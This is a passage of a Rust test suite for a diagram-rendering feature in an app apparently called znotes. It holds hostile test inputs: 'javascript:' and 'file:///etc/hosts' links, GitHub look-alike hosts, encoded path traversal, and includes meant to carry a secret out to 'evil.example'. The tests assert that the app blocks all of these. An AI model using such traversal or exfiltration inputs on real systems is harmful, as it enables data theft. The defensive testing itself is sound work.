    for bad in ["\"javascript:alert(1)\"", "\"file:///etc/hosts\"", "\"java script:x\"", "call f()"] {
        assert_eq!(mermaid(bad), Some((2, None)), "{bad}");
    }
}

/// C4 of GitHub is inside znotes, however its address is written. What only looks like it is not.
#[test]
fn c4_and_what_looks_like_it() {
    let mut raw = Raw::new(Language::PlantUml);
    let mut draw = |start: &str| raw.draw(&format!("@startuml\n{start}\nPerson(u, \"User\")\n@enduml"));
    let home = "https://raw.githubusercontent.com/plantuml-stdlib/C4-PlantUML";
    let drawn = draw("!include <C4/C4_Container>").unwrap();
    assert_eq!((&*drawn.kind, drawn.backing), ("c4", Backing::Light));
    for start in [
        "!include <C4/C4_Container.puml>".into(),
        "!include <c4/c4_container.PUML>".into(),
        format!("!include {home}/feature/a+b/C4_Container.puml"),
        format!("!include {home}/release%2F1-0/C4_Container.puml"),
        format!("!include {home}/master/C4_Container.puml"),
        format!("!includeurl {home}/v2.9.0/C4_Container.puml"),
        format!("!define V v2.9.0\n!include {home}/V/C4_Container.puml"),
        format!("!$branch = \"release/1-0\"\n!include {home}/$branch/C4_Container.puml"),
        format!("!define C4 {home}/refs/heads/master\n!include C4/C4_Container.puml"),
        "!include https://github.com/plantuml-stdlib/C4-PlantUML/blob/master/C4_Container.puml?raw=true".into(),
    ] {
        let other = draw(&start).unwrap_or_else(|e| panic!("{start}: {e:?}"));
        let parts = |svg: &str| svg.matches("<text").count();
        assert_eq!((other.size, parts(&other.svg)), (drawn.size, parts(&drawn.svg)), "{start}");
    }
    for address in [
        "https://raw.githubusercontent.com.evil.example/plantuml-stdlib/C4-PlantUML/master/C4_Container.puml",
        "https://evil.example/raw.githubusercontent.com/plantuml-stdlib/C4-PlantUML/master/C4_Container.puml",
        "https://raw.githubusercontent.com@example.com/plantuml-stdlib/C4-PlantUML/master/C4_Container.puml",
        "https://raw.githubusercontent.com/somebody/C4-PlantUML/master/C4_Container.puml",
        "https://raw.githubusercontent.com/plantuml-stdlib/C4-PlantUML/../../somebody/x/master/C4_Container.puml",
        "https://raw.githubusercontent.com/plantuml-stdlib/C4-PlantUML/%2e%2e/%2E./somebody/x/master/C4_Container.puml",
        "https://raw.githubusercontent.com/plantuml-stdlib/C4-PlantUML/..%2f..%2Fsomebody/x/master/C4_Container.puml",
        "https://raw.githubusercontent.com/plantuml-stdlib/C4-PlantUML/..%5C..%5Csomebody/x/master/C4_Container.puml",
        "https://raw.githubusercontent.com/plantuml-stdlib/C4-PlantUML/master/%2e%2e/C4_Container.puml",
        "https://raw.githubusercontent.com/plantuml-stdlib/C4-PlantUML/100%/C4_Container.puml",
        "https://raw.githubusercontent.com/plantuml-stdlib/C4-PlantUML/master/C4_Other.puml",
        "https://raw.githubusercontent.com/plantuml-stdlib/C4-PlantUML/master/percy/C4_Container.puml.txt",
        "C4_Container.puml",
    ] {
        let failure = draw(&format!("!include {address}")).map(|d| d.kind).unwrap_err();
        assert_eq!(failure, Failure::new(Fault::Asked, 0, address));
    }
}

/// In Lockdown Mode programs may not make code while they run. Without that the engines are slower, and draw the same.
#[test]
fn lockdown_mode() {
    let (tx, rx) = channel();
    let tx = Mutex::new(tx);
    let done = Arc::new(move |job, drawn| tx.lock().unwrap().send((job, drawn)).is_ok());
    let copy = std::env::temp_dir().join(format!("znotes-lockdown-{}", std::process::id()));
    std::fs::copy(&*PROGRAM, &copy).unwrap();
    let d = Drawer::with(copy.clone(), done, PATIENT, NEVER_IDLE, || true);
    d.draw(1, plantuml("A -> B"));
    d.draw(2, source("graph TD; A-->B"));
    for _ in 0..2 {
        assert!(rx.recv_timeout(LONG).unwrap().1.is_ok());
    }
    let pids = children(copy.file_name().unwrap().to_str().unwrap());
    assert_eq!(pids.len(), 2);
    for pid in pids {
        assert!(started_with(pid).contains(&"JSC_useJIT=0".into()));
    }
    std::fs::remove_file(&copy).unwrap();
    // macOS tells the mode only on the main thread. Tests run on others, and there it must not say that all is allowed.
    assert!(diagram_load::lockdown());
}

extern "C" {
    fn proc_pid_rusage(pid: c_int, version: c_int, to: *mut u64) -> c_int;
}

/// Many different diagrams one after another do not make the process grow without end.
#[test]
fn memory_has_a_limit() {
    let copy = std::env::temp_dir().join(format!("znotes-memory-{}", std::process::id()));
    std::fs::copy(&*PROGRAM, &copy).unwrap();
    let name = copy.file_name().unwrap().to_str().unwrap();
    let (d, rx) = drawer(&copy);
    let all: Vec<_> = samples("plantuml", "puml").into_iter().filter(|f| f.1.contains("C4")).cycle().take(20).collect();
    let mut most = 0;
    for (i, (_, text)) in all.iter().enumerate() {
        d.draw(i as u64, plantuml(&text.replace("@enduml", &format!("' {i}\n@enduml"))));
        let drawn = rx.recv_timeout(LONG).unwrap().1;
        assert!(drawn.is_ok(), "{text}: {:?}", drawn.err());
        for pid in children(name) {
            let mut all = [0u64; 12];
            // SAFETY: the structure `rusage_info_v0` has this size.
            unsafe { proc_pid_rusage(pid, 0, all.as_mut_ptr()) };
            most = most.max(all[9]);
        }
    }
    std::fs::remove_file(&copy).unwrap();
    println!("the most memory after a drawing: {} MB", most >> 20);
    assert!(most > 0 && most <= 256 << 20, "{most}");
}

/// A picture of the author may be anywhere; the page must not go there.
#[test]
fn nothing_is_loaded_from_a_diagram() {
    let (d, rx) = drawer(Path::new(&*PROGRAM));
    let text = "flowchart TD\n  A@{ img: \"https://example.com/a.png\", label: \"L\", h: 60, w: 60 }\n  A --> B\n  \
        click B \"javascript:alert(1)\"\n  click A \"https://example.com/\"";
    let before = Raw::new(Language::Mermaid).draw(text).unwrap().svg;
    assert!(before.contains("https://example.com/a.png"), "the engine lets it through: {before}");
    d.draw(1, source(text));
    let svg = rx.recv_timeout(LONG).unwrap().1.unwrap().svg;
    assert!(!svg.contains("example.com") && !svg.contains("javascript") && svg.contains(">B<"), "{svg}");
}

// ---- What a diagram includes -------------------------------------------------------------------------------------

/// A folder of a document and what is around it. Every drawing is a new state of the tab.
struct Tab {
    root: PathBuf,
    access: Access,
}

impl Tab {
    fn new(name: &str) -> Tab {
        let root = std::env::temp_dir().join(format!("znotes-include-{}-{name}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(root.join("doc")).unwrap();
        let root = root.canonicalize().unwrap();
        Tab { access: Access { tab: 1, folder: Some(root.join("doc")), ..Access::default() }, root }
    }

    /// Next to the document.
    fn write(&self, name: &str, text: &str) {
        std::fs::write(self.root.join("doc").join(name), text).unwrap();
    }

    fn page(&mut self, address: &str, text: &str) {
        self.access.pages.insert(Address::written(address).unwrap(), Page::Text(text.into()));
    }

    fn source(&mut self, text: &str) -> Source {
        self.access.epoch += 1;
        Source { includes: Some(Arc::new(self.access.clone())), ..plantuml(&format!("@startuml\n{text}\n@enduml")) }
    }

    /// The same for Structurizr; the text is that of its model, from the third line on.
    fn draw_model(&mut self, drawer: &(Drawer, Answers), text: &str) -> Result<Drawing, Trouble> {
        let text = format!("workspace {{\nmodel {{\n{text}\n}}\n}}");
        self.access.epoch += 1;
        drawer.0.draw(1, Source { includes: Some(Arc::new(self.access.clone())), ..structurizr(&text) });
        drawer.1.recv_timeout(LONG).unwrap().1
    }

    fn draw(&mut self, drawer: &(Drawer, Answers), text: &str) -> Result<Drawing, Trouble> {
        drawer.0.draw(1, self.source(text));
        drawer.1.recv_timeout(LONG).unwrap().1
    }

    /// Texts of the picture.
    fn texts(&mut self, drawer: &(Drawer, Answers), text: &str) -> Vec<String> {
        let svg = self.draw(drawer, text).unwrap_or_else(|e| panic!("{e:?}: {text}")).svg;
        let document = roxmltree::Document::parse(&svg).unwrap();
        let mut all: Vec<_> = document
            .descendants()
            .filter(|n| n.has_tag_name("text"))
            .filter_map(|n| n.text())
            .map(str::to_string)
            .collect();
        // The sign of a class.
        all.retain(|t| t != "C");
        all.sort();
        all.dedup();
        all
    }

    fn addresses(&mut self, drawer: &(Drawer, Answers), text: &str) -> Vec<String> {
        match self.draw(drawer, text) {
            Err(Trouble::Include(Problem::Needs(n))) => {
                assert!(n.files.is_empty(), "{n:?}");
                n.addresses.iter().map(Address::to_string).collect()
            }
            other => panic!("{other:?}: {text}"),
        }
    }
}

impl Drop for Tab {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.root);
    }
}

fn include(problem: Problem) -> Result<Drawing, Trouble> {
    Err(Trouble::Include(problem))
}

/// Paths that the engine puts together take the time of the drawing: what does not fit into it is not drawn, and the
/// others are.
#[test]
fn time_of_built_paths() {
    let mut tab = Tab::new("time");
    tab.write("com.puml", "!include <C4/C4_Container>");
    let one = |i: u32| {
        let lines =
            (0..12).map(|n| format!("Person(p{n}, \"P{i}_{n}\")\nRel(p{n}, s, \"uses\")\n")).collect::<String>();
        format!("!$f = \"com\" + \".puml\"\n!include $f\nSystem(s, \"S\")\n{lines}")
    };
    let many = |count| (0..count).map(one).collect::<Vec<_>>().join("\n@enduml\n@startuml\n");
    // As soon as there is time for one of them, on this machine and as busy as it is, there is an answer.
    let mut longest = Duration::from_secs(1);
    let shown = loop {
        match tab.draw(&drawer_with(Path::new(&*PROGRAM), longest, NEVER_IDLE), &many(20)) {
            Err(Trouble::TooLong) if longest < LONG => longest = longest.mul_f64(1.5),
            other => break other.map(|d| d.shown),
        }
    };
    assert!(matches!(shown, Ok((1..=19, 20))), "{longest:?}: {shown:?}");
}

/// AC-D7.
#[test]
fn files_of_a_diagram() {
    let mut tab = Tab::new("files");
    let d = drawer(Path::new(&*PROGRAM));
    std::fs::create_dir_all(tab.root.join("doc/sub")).unwrap();
    tab.write("a.puml", "!include sub/b.puml\n!$name = \"c\"\nclass A");
    tab.write("sub/b.puml", "!include ../e.puml\nclass B");
    tab.write("c.puml", "class Third");
    tab.write("e.puml", "class E\n!startsub X\nclass X\n!endsub");
    // The name of the third file is known only to the engine.
    assert_eq!(tab.texts(&d, "!include a.puml\n!include $name.puml"), ["A", "B", "E", "Third", "X"]);
    assert_eq!(tab.texts(&d, "!includesub e.puml!X\nclass Y"), ["X", "Y"]);
    // A theme of a folder is a file too, and so are its values.
    tab.write("puml-theme-mine.puml", "!$THEME = \"mine\"\nclass T");
    assert_eq!(tab.texts(&d, "!theme mine from .\nclass Y"), ["T", "Y"]);
    // They are read each time.
    tab.write("c.puml", "class New");
    assert_eq!(tab.texts(&d, "!include c.puml"), ["New"]);

    let secret = tab.root.join("secret.puml");
    std::fs::write(&secret, "class Secret").unwrap();
    let ask = || include(Problem::Needs(Box::new(Needs { files: [secret.clone()].into(), ..Needs::default() })));
    std::os::unix::fs::symlink(&secret, tab.root.join("doc/link.puml")).unwrap();
    for path in ["../secret.puml", "link.puml", secret.to_str().unwrap()] {
        assert_eq!(tab.draw(&d, &format!("!include {path}")), ask(), "{path}");
    }
    tab.write("path.puml", "!$up = \"../secret.puml\"");
    assert_eq!(tab.draw(&d, "!include path.puml\n!include $up"), ask(), "a path from a file");
    tab.access.files.insert(secret.clone());
    assert_eq!(tab.texts(&d, "!include path.puml\n!include $up"), ["Secret"]);
    let mut other = Tab { root: tab.root.clone(), access: Access { tab: 2, files: [].into(), ..tab.access.clone() } };
    assert_eq!(other.draw(&d, "!include link.puml"), ask(), "another tab");
    assert_eq!(tab.draw(&d, "!include none.puml"), include(Problem::NoFile("none.puml".into())));
    tab.access.folder = None;
    assert_eq!(tab.draw(&d, "!include a.puml"), include(Problem::NotSaved));
}

#[test]
fn files_that_include_themselves() {
    let mut tab = Tab::new("circles");
    let d = drawer(Path::new(&*PROGRAM));
    tab.write("a.puml", "!include b.puml\nclass A");
    tab.write("b.puml", "!include a.puml\nclass B");
    tab.write("many.puml", "!include_many many.puml");
    assert_eq!(tab.draw(&d, "!include a.puml"), include(Problem::Circle("a.puml".into())));
    assert_eq!(tab.draw(&d, "!include_many many.puml"), include(Problem::Circle("many.puml".into())));
    // Twice is no circle.
    tab.write("c.puml", "!include d.puml\nclass Second");
    tab.write("d.puml", "class D");
    assert_eq!(tab.texts(&d, "!include d.puml\n!include c.puml\n!include_many c.puml"), ["D", "Second"]);
    // In any diagram of a block, also a path that only the engine can put together.
    let next = "class First\n@enduml\n@startuml\n";
    assert_eq!(tab.texts(&d, &format!("{next}!include c.puml")), ["D", "First", "Second"]);
    assert_eq!(tab.texts(&d, &format!("{next}!$f = \"d\" + \".puml\"\n!include $f")), ["D", "First"]);
    let web = format!("{next}!include https://a.b/x.puml");
    assert_eq!(tab.addresses(&d, &web), ["https://a.b/x.puml"]);
}

/// Nothing of a file or of an answer gets into an address that is offered, and no address is chosen by them.
#[test]
fn addresses_of_a_diagram() {
    let mut tab = Tab::new("addresses");
    let d = drawer(Path::new(&*PROGRAM));
    tab.write("key.puml", "!$key = \"secret\"\n!define KEY secret");
    tab.write("base.puml", "!include BASE/x.puml");
    tab.write("one.puml", "!include https://a.b/one.puml");
    tab.write("two.puml", "!include https://a.b/two.puml");
    let built = |address: &str| include(Problem::BuiltAddress(address.into()));
    let from_file = "!include key.puml\n!include https://evil.example/$key";
    assert_eq!(tab.draw(&d, from_file), built("https://evil.example/secret"));
    let define = "!define BASE https://evil.example\n!include base.puml";
    assert_eq!(tab.draw(&d, define), built("https://evil.example/x.puml"));
    let key = "!include key.puml\n!include https://evil.example/KEY";
    assert_eq!(tab.draw(&d, key), built("https://evil.example/secret"));
    let condition =
        "!include key.puml\n!if ($key == \"secret\")\n!include https://a.b/1\n!else\n!include https://a.b/2\n!endif";
    assert_eq!(tab.addresses(&d, condition), ["https://a.b/1", "https://a.b/2"]);
    let choice = "!include key.puml\n!$f = \"one.puml\"\n!if ($key == \"secret\")\n!$f = \"two\" + \".puml\"\n!endif\n!include $f";
    assert_eq!(tab.draw(&d, choice), built("https://a.b/two.puml"), "a file that the engine has chosen");
    // Of an answer.
    tab.page("https://a.b/answer", "!$key = \"secret\"");
    assert_eq!(
        tab.draw(&d, "!include https://a.b/answer\n!include https://evil.example/$key"),
        built("https://evil.example/secret")
    );
    // A process that has seen a file is not the one that puts addresses together.
    assert_eq!(tab.texts(&d, "!include key.puml\nclass $key"), ["secret"]);
    let build = |name: &str| {
        format!("!procedure $icon($n)\n!include https://a.b/$n.puml\n!endprocedure\n$icon(\"{name}\")\n$icon(\"y\")")
    };
    assert_eq!(tab.addresses(&d, &build("x")), ["https://a.b/x.puml", "https://a.b/y.puml"]);
    assert_eq!(tab.addresses(&d, &format!("!include key.puml\n{}", build("z$key"))), ["https://a.b/y.puml"]);
    tab.page("https://a.b/x.puml", "class X");
    tab.page("https://a.b/y.puml", "class Y");
    assert_eq!(tab.texts(&d, &build("x")), ["X", "Y"]);
    for (address, good) in [
        ("https://a.b/$n?q=1", false),
        ("https://a.b:81/$n", false),
        ("https://localhost/$n", false),
        ("https://a.b/$n", true),
    ] {
        let text = format!("!procedure $i($n)\n!include {address}\n!endprocedure\n$i(\"x\")");
        match tab.draw(&d, &text) {
            Err(Trouble::Include(Problem::Needs(_))) => assert!(good, "{address}"),
            Err(Trouble::Include(Problem::BuiltAddress(_) | Problem::BadAddress(_))) => assert!(!good, "{address}"),
            other => panic!("{address}: {other:?}"),
        }
    }
}

/// AC-D8.
#[test]
fn files_from_the_web() {
    let mut tab = Tab::new("web");
    let d = drawer(Path::new(&*PROGRAM));
    let icons = "https://raw.githubusercontent.com/tupadr3/plantuml-icon-font-sprites/master/devicons";
    let text = format!("!define DEVICONS {icons}\n!include DEVICONS/java.puml\nclass A");
    let java = format!("{icons}/java.puml");
    assert_eq!(tab.addresses(&d, &text), [&*java]);
    tab.write("common.puml", &text);
    assert_eq!(tab.addresses(&d, "!include common.puml"), [&*java]);
    tab.write("near.puml", "class Local");
    tab.page(&java, "!include near.puml\nclass Java");
    let near = format!("{icons}/near.puml");
    assert_eq!(tab.addresses(&d, &text), [&*near], "of the server, not of the document");
    tab.page(&near, "class Near");
    assert_eq!(tab.texts(&d, &text), ["A", "Java", "Near"]);
    assert_eq!(tab.texts(&d, "!include common.puml"), ["A", "Java", "Near"]);

    let theme = "!theme x from https://a.b/themes\nclass A";
    assert_eq!(tab.addresses(&d, theme), ["https://a.b/themes/puml-theme-x.puml"]);
    tab.page("https://a.b/themes/puml-theme-x.puml", "class Theme");
    assert_eq!(tab.texts(&d, theme), ["A", "Theme"]);
    assert_eq!(tab.addresses(&d, "!include https://a.b/x.puml?raw=true"), ["https://a.b/x.puml?raw=true"]);
    tab.page("https://a.b/x.puml?raw=true", "class Raw");
    assert_eq!(tab.texts(&d, "!include https://a.b/x.puml?raw=true"), ["Raw"]);

    // The engine says that the block asks, whoever has written the procedure.
    std::fs::write(tab.root.join("secret.puml"), "class Secret").unwrap();
    tab.write("puml-theme-mine.puml", "class T");
    for (line, path) in [
        ("!include near.puml", "near.puml"),
        ("!include none.puml", "none.puml"),
        ("!include ../secret.puml", "../secret.puml"),
        ("!theme mine from .", "./puml-theme-mine.puml"),
    ] {
        tab.page("https://a.b/lib", &format!("!procedure $inc()\n{line}\n!endprocedure\nclass Lib"));
        for asked in [
            "https://a.b/near.puml",
            "https://a.b/none.puml",
            "https://a.b/secret.puml",
            "https://a.b/puml-theme-mine.puml",
        ] {
            tab.page(asked, "class Other");
        }
        let refused = include(Problem::BuiltPath(path.into()));
        assert_eq!(tab.draw(&d, "!include https://a.b/lib\n$inc()"), refused, "{line}");
    }
    // What the user has written works as before, also when only the engine can read it.
    tab.page("https://a.b/lib", "class Lib");
    assert_eq!(tab.texts(&d, "!include https://a.b/lib\n!include near.puml"), ["Lib", "Local"]);
    let built = "!include https://a.b/lib\n!$n = \"near\" + \".puml\"\n!include $n";
    assert_eq!(tab.texts(&d, built), ["Lib", "Local"]);

    // The library of PlantUML, in any case of letters.
    let library = tab.addresses(&d, "!include <Office/Servers/Web_Server>\nclass A");
    assert!(library.len() == 1 && library[0].ends_with("/stdlib/Office/Servers/Web_Server.puml"), "{library:?}");
    tab.page(&library[0], "class Server");
    assert_eq!(tab.texts(&d, "!include <Office/Servers/Web_Server>\nclass A"), ["A", "Server"]);
    // As they are there: with signs of a diagram around, and under another name.
    let common = "' Of an icon\n@startuml\n!define ENTITY(sprite, alias) rectangle \"<$sprite>\" as alias\n@enduml\n";
    let dot = format!(
        "@startuml\nsprite $dot [16x16/16] {{\n{}}}\n!define DOT(alias) ENTITY(dot, alias)\n@enduml\n",
        "0123456789ABCDEF\n".repeat(16)
    );
    let icons = "!include <tupadr3/common>\n!include <awslib/Icons/Dot>\nDOT(x)\nrectangle Near";
    let library = tab.addresses(&d, icons);
    assert!(library[0].ends_with("/stdlib/awslib14/Icons/Dot.puml") && library[1].ends_with("/tupadr3/common.puml"));
    tab.page(&library[0], &dot);
    tab.page(&library[1], common);
    let drawn = tab.draw(&d, icons).unwrap();
    assert!(drawn.svg.contains(">Near<") && drawn.svg.contains("<image"), "{}", drawn.svg);
    assert_eq!(tab.draw(&d, "!include <C4/C4_Context>\nPerson(a, \"A\")").unwrap().kind, "c4");
    // Only what the engine comes to is a mistake.
    let far = "!if (1 == 2)\n!include http://a.b/x\n!endif\nclass A";
    assert_eq!(tab.texts(&d, far), ["A"]);
    assert_eq!(tab.draw(&d, "!include http://a.b/x"), include(Problem::BadAddress("http://a.b/x".into())));
}

// ---- Structurizr -----------------------------------------------------------------------------------------------

fn structurizr(text: &str) -> Source {
    Source { language: Language::Structurizr, ..source(text) }
}

/// Every view of the examples goes the way of any other picture, and its parts know their lines.
#[test]
fn views_of_structurizr() {
    let mut raw = Raw::new(Language::Structurizr);
    let (mut kinds, mut linked) = (BTreeMap::new(), std::collections::BTreeSet::new());
    for folder in ["structurizr/own", "structurizr/upstream"] {
        for (file, text) in samples(folder, "dsl") {
            let views = match raw.draw(&text) {
                Ok(drawing) => drawing.views,
                Err(failure) => {
                    assert!(!failure.code.is_empty(), "{file:?}: {failure:?}");
                    failure.views
                }
            };
            for view in views.iter() {
                let drawing = match raw.draw_view(&text, Some(view.id)) {
                    Ok(drawing) => drawing,
                    Err(failure) => {
                        assert!(!failure.code.is_empty() && failure.views == views, "{file:?}: {failure:?}");
                        continue;
                    }
                };
                assert_eq!((&drawing.views, &*drawing.kind), (&views, view.kind.name()), "{file:?}");
                let map = |root: roxmltree::Node| diagram_map::spots(root, drawing.size, Language::Structurizr, &text);
                let (svg, spots) = svg_clean::clean_and(&drawing.svg, drawing.size, map).unwrap();
                assert_eq!(svg.matches("<text").count(), drawing.svg.matches("<text").count(), "{file:?}");
                assert!(spots.iter().any(|s| s.line > 0), "{file:?}");
                for link in spots.iter().filter_map(|s| s.link.as_deref()) {
                    let is_written =
                        [format!("url {link}\n"), format!("url \"{link}\"\n")].iter().any(|l| text.contains(l));
                    assert!(is_written, "{file:?}: {link}");
                    linked.insert(file.file_name().unwrap().to_string_lossy().into_owned());
                }
                *kinds.entry(view.kind.name()).or_insert(0) += 1;
            }
        }
    }
    println!("{kinds:?} {linked:?}");
    assert!(linked.contains("bulk.dsl"), "the address of what `!elements` finds");
    assert_eq!(
        kinds.keys().copied().collect::<Vec<_>>(),
        ["component", "container", "deployment", "dynamic", "filtered", "systemContext", "systemLandscape"]
    );
}

/// A trouble with the line of the text that it is about, or that includes the file with it.
fn placed(line: u32, file: Option<(&str, u32)>, trouble: Trouble) -> Result<Drawing, Trouble> {
    let file = file.map(|(name, line)| (name.to_string(), line));
    Err(Trouble::At(diagram_load::Spot { line, file }, Box::new(trouble)))
}

/// AC-12, FR-17, FR-21.
#[test]
fn files_and_folders_of_structurizr() {
    let mut tab = Tab::new("dsl-files");
    let d = drawer(Path::new(&*PROGRAM));
    for folder in ["doc/people/later", "out"] {
        std::fs::create_dir_all(tab.root.join(folder)).unwrap();
    }
    tab.write("people/a.dsl", "ann = person Ann\n");
    tab.write("people/later/b.dsl", "\nbob = person Bob\n!include ../../knows.dsl");
    tab.write("knows.dsl", "ann -> bob Knows");
    let good = "!const WHERE people\n!include ${WHERE}\nperson Own";
    let drawing = tab.draw_model(&d, good).unwrap();
    for name in ["Ann", "Bob", "Own", "Knows"] {
        assert!(drawing.svg.contains(&format!(">{name}<")), "{name}: {}", drawing.svg);
    }
    let mut lines: Vec<u32> = drawing.spots.iter().map(|s| s.line).filter(|l| *l > 0).collect();
    lines.sort_unstable();
    lines.dedup();
    assert_eq!(lines, [4, 5], "a click leads to the line that includes it");

    // The one outside waits, alone or with others.
    std::fs::write(tab.root.join("out/c.dsl"), "person Cat").unwrap();
    std::fs::write(tab.root.join("d.dsl"), "person Dan").unwrap();
    let out = tab.root.join("out");
    let ask = |file: bool| {
        let files = file.then(|| tab_file(&out)).into_iter().collect();
        include(Problem::Needs(Box::new(Needs { folders: [out.clone()].into(), files, ..Needs::default() })))
    };
    assert_eq!(tab.draw_model(&d, "!include people\n!include ../out"), ask(false));
    assert_eq!(tab.draw_model(&d, "!include ../d.dsl\n!include ../out"), ask(true));
    tab.access.folders.insert(out.clone());
    tab.access.files.insert(tab_file(&out));
    let svg = tab.draw_model(&d, "!include ../d.dsl\n!include ../out").unwrap().svg;
    assert!(svg.contains(">Cat<") && svg.contains(">Dan<"));

    // The place of a mistake is said: the line of the text, the file and the line there.
    let problem = |p| Trouble::Include(p);
    tab.write("bad.dsl", "person A\n!include none.dsl");
    tab.write("circle.dsl", "\n!include again.dsl");
    tab.write("again.dsl", "!include circle.dsl");
    tab.write("own.dsl", "!include ../doc");
    tab.write("wrong.dsl", "person A\nwhat");
    let none = || problem(Problem::NoFile("none.dsl".into()));
    let circle = problem(Problem::Circle("circle.dsl".into()));
    assert_eq!(tab.draw_model(&d, "\n!include none.dsl"), placed(4, None, none()));
    assert_eq!(tab.draw_model(&d, "\n!include bad.dsl"), placed(4, Some(("bad.dsl", 2)), none()));
    assert_eq!(tab.draw_model(&d, "!include circle.dsl"), placed(3, Some(("again.dsl", 1)), circle));
    for own in [".", ".."] {
        assert_eq!(
            tab.draw_model(&d, &format!("!include {own}")),
            placed(3, None, problem(Problem::OwnFolder(own.into())))
        );
    }
    let own = problem(Problem::OwnFolder("../doc".into()));
    assert_eq!(tab.draw_model(&d, "!include own.dsl"), placed(3, Some(("own.dsl", 1)), own));
    match tab.draw_model(&d, "!include wrong.dsl") {
        Err(Trouble::At(spot, trouble)) => {
            assert_eq!((spot.line, spot.file), (3, Some(("wrong.dsl".into(), 2))));
            assert!(matches!(*trouble, Trouble::Failed(f) if f.code == "Unexpected" && f.message == "what"));
        }
        other => panic!("{other:?}"),
    }
    // No part of a folder is drawn.
    std::os::unix::fs::symlink("/etc/hosts", tab.root.join("doc/people/z")).unwrap();
    let link = problem(Problem::LinkInFolder("people/z".into()));
    assert_eq!(tab.draw_model(&d, "!include people"), placed(3, None, link));
    tab.access.folder = None;
    assert_eq!(tab.draw_model(&d, "!include knows.dsl"), placed(3, None, problem(Problem::NotSaved)));
}

/// Next to `out`.
fn tab_file(out: &Path) -> PathBuf {
    out.with_file_name("d.dsl")
}

/// Nothing of a file gets into an address. The program knows all values, and still nobody is asked about such a one.
#[test]
fn addresses_of_structurizr() {
    let mut tab = Tab::new("dsl-web");
    let d = drawer(Path::new(&*PROGRAM));
    let evil = "https://evil.example";
    tab.write("key.dsl", "!const KEY secret\n!var NAME secret");
    tab.write("uses.dsl", &format!("!include {evil}/${{OWN}}"));
    let built = || Trouble::Include(Problem::BuiltAddress(format!("{evil}/secret")));
    for (text, line) in [
        (format!("!include key.dsl\n!include {evil}/${{KEY}}"), 4),
        (format!("!include key.dsl\n!const A ${{KEY}}\n!include {evil}/${{A}}"), 5),
        (format!("!include key.dsl\n!const A ${{KEY}}\n!const B ${{A}}\n!include {evil}/${{B}}"), 6),
        (format!("!var NAME own\n!include key.dsl\n!include {evil}/${{NAME}}"), 5),
    ] {
        assert_eq!(tab.draw_model(&d, &text), placed(line, None, built()), "{text}");
    }
    let text = "!const OWN secret\n!include uses.dsl";
    assert_eq!(tab.draw_model(&d, text), placed(4, Some(("uses.dsl", 1)), built()));
    let home = Trouble::Include(Problem::BadAddress(format!("{evil}/${{HOME}}")));
    assert_eq!(tab.draw_model(&d, &format!("!include {evil}/${{HOME}}")), placed(3, None, home));
    let home = Trouble::Include(Problem::NoFile("${HOME}/x".into()));
    assert_eq!(tab.draw_model(&d, "!include ${HOME}/x"), placed(3, None, home));

    // What stands in one text is offered, and what comes is read as a file.
    let good = "!const HOST a.b\n!include https://${HOST}/x/a.dsl\n!include key.dsl\nperson \"${KEY}\"";
    let needs = |address: &str| {
        let addresses = [Address::written(address).unwrap()].into();
        include(Problem::Needs(Box::new(Needs { addresses, ..Needs::default() })))
    };
    assert_eq!(tab.draw_model(&d, good), needs("https://a.b/x/a.dsl"));
    tab.page("https://a.b/x/a.dsl", "person Far\n!include b.dsl");
    assert_eq!(tab.draw_model(&d, good), needs("https://a.b/x/b.dsl"));
    tab.page("https://a.b/x/b.dsl", "person Farther");
    let svg = tab.draw_model(&d, good).unwrap().svg;
    assert!([">Far<", ">Farther<", ">secret<"].iter().all(|t| svg.contains(t)), "{svg}");
    tab.page("https://a.b/x/b.dsl", "\n!include /etc/hosts");
    let disk = Trouble::Include(Problem::DiskFromWeb("/etc/hosts".into()));
    assert_eq!(tab.draw_model(&d, good), placed(4, Some(("https://a.b/x/b.dsl", 2)), disk));
}

/// FR-23, AC-14: a link stands in the text of the diagram itself, whole, and leads where links of other diagrams may.
#[test]
fn links_of_structurizr() {
    let mut tab = Tab::new("dsl-links");
    let d = drawer(Path::new(&*PROGRAM));
    tab.write(
        "key.dsl",
        "!const KEY https://evil.example\nfar = person Far {\nurl https://evil.example/far\n}\nnear = person Near {\nurl https://a.b/1\n}",
    );
    let long = "https://a.b:8080/x?y=1&z=\\\"<a>'#c";
    let whole = long.replace('\\', "");
    let text = format!(
        "!include key.dsl\nann = person Ann {{\nurl https://a.b/1\n}}\nshop = softwareSystem Shop {{\nurl \"{long}\"\n}}\nann -> shop Buys {{\nurl docs/x.md\n}}"
    );
    let drawing = tab.draw_model(&d, &text).unwrap();
    assert!(!drawing.svg.contains("<a") && !drawing.svg.contains("a.b"), "{}", drawing.svg);
    let link = |words: &str| at(&drawing, words).map(|s| (s.line, s.link.as_deref()));
    assert_eq!(link("Ann"), Some((4, Some("https://a.b/1"))));
    assert_eq!(link("Shop"), Some((7, Some(&*whole))));
    assert_eq!(link("Buys"), Some((10, Some("docs/x.md"))));
    assert_eq!(link("Far"), Some((3, None)), "it is written only in the file");
    assert_eq!(link("Near"), Some((3, Some("https://a.b/1"))));
    for bad in [
        "javascript:alert(1)",
        "\"java script:x\"",
        "file:///etc/hosts",
        "data:text/html,x",
        "//a.b/x",
        "${KEY}/x",
        "https://a.b/${KEY}",
        "https://a.b/${NOTHING}",
        "{workspace}/diagrams#x",
        "\"\"",
    ] {
        let drawing = tab.draw_model(&d, &format!("!include key.dsl\nperson Ann {{\nurl {bad}\n}}")).unwrap();
        assert_eq!(at(&drawing, "Ann").map(|s| (s.line, s.link.as_deref())), Some((4, None)), "{bad}");
    }
}

/// FR-5: the same text with other keys gives other pictures, and none has a list.
#[test]
fn views_by_their_keys() {
    let d = drawer(Path::new(&*PROGRAM));
    let text = "workspace {\nmodel {\nann = person Ann\nshop = softwareSystem Shop {\nweb = container Web\n}\nann -> web Buys\n}\nviews {\nsystemContext shop around {\ninclude *\n}\nfiltered around include Person people\ncontainer shop inside {\ninclude *\n}\n}\n}";
    let with = |key: &str| Source { key: Some(key.into()), ..structurizr(text) };
    for (key, kind, has_web) in [("around", "systemContext", false), ("inside", "container", true)] {
        let drawing = drawn(&d, with(key));
        assert_eq!((&*drawing.kind, drawing.svg.contains(">Web<")), (kind, has_web));
        assert!(drawing.views.is_empty());
    }
    assert_eq!(drawn(&d, structurizr(text)).views.len(), 2);
    d.0.draw(1, with("no"));
    match d.1.recv_timeout(LONG).unwrap().1 {
        Err(Trouble::Failed(f)) => {
